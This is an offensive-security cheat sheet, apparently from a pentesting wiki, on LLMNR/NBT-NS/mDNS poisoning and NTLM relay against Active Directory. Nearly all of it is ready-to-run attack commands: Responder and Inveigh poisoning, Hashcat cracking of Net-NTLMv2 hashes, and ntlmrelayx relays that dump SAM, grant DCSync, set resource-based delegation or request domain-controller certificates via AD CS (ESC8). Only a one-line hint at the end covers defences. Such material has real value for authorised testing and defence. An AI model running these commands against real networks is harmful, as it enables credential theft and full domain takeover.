# Poisoning & NTLM Relay

Capture or relay Net-NTLMv1/v2 authentication on the local subnet when name resolution falls back to broadcast protocols or when hosts lack SMB/LDAP signing.

---

## 1. LLMNR / NBT-NS / mDNS Poisoning

### Prerequisites
- Same Layer-2 broadcast domain as target clients.
- LLMNR/NBT-NS/mDNS enabled on Windows hosts.

{% tabs %}
{% tab title="Linux (Responder)" %}
```bash
# Passive analysis first (listen without poisoning)
sudo responder -I eth0 -A

# Active poisoning (SMB/HTTP/LDAP/WPAD)
sudo responder -I eth0 -wdP
```
{% endtab %}
{% tab title="Windows (Inveigh)" %}
```powershell
. C:\AD\Tools\Inveigh.ps1
Invoke-Inveigh -ConsoleOutput Y -NBNS Y -LLMNR Y -mDNS Y
```
{% endtab %}
{% endtabs %}

Crack captured Net-NTLMv2 hashes with Hashcat mode `-m 5600`.

---

## 2. NTLM Relay (`ntlmrelayx`)

Instead of cracking Net-NTLMv2 offline, relay the incoming authentication directly to a target service (SMB without signing, LDAP/LDAPS without signing/channel binding, MSSQL, or AD CS HTTP Web Enrollment).

### Prerequisites
- Turn **OFF** SMB and HTTP servers in `/etc/responder/Responder.conf` when pairing with `ntlmrelayx`.
- Target service must not enforce signing / EPA / Channel Binding.

{% tabs %}
{% tab title="Linux (ntlmrelayx)" %}
```bash
# Relay to SMB hosts with signing disabled (dumps SAM or executes command)
impacket-ntlmrelayx -tf relay_targets.txt -smb2support

# Relay to LDAP/LDAPS (create computer account, grant DCSync, or set RBCD)
impacket-ntlmrelayx -t ldaps://<DC_IP> --delegate-access
impacket-ntlmrelayx -t ldap://<DC_IP> --escalate-user <USER>

# Relay to AD CS Web Enrollment (ESC8)
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```
{% endtab %}
{% tab title="Windows (Inveigh + Relay)" %}
```powershell
# Inveigh-Relay / Invoke-Tater are legacy; prefer pivoting via SOCKS to Linux ntlmrelayx
```
{% endtab %}
{% endtabs %}

{% hint style="warning" %}
**OPSEC & Defense:** Enforce **SMB Signing**, **LDAP Signing + Channel Binding**, and **EPA** on AD CS/IIS. Disable LLMNR/NBT-NS via GPO.
{% endhint %}

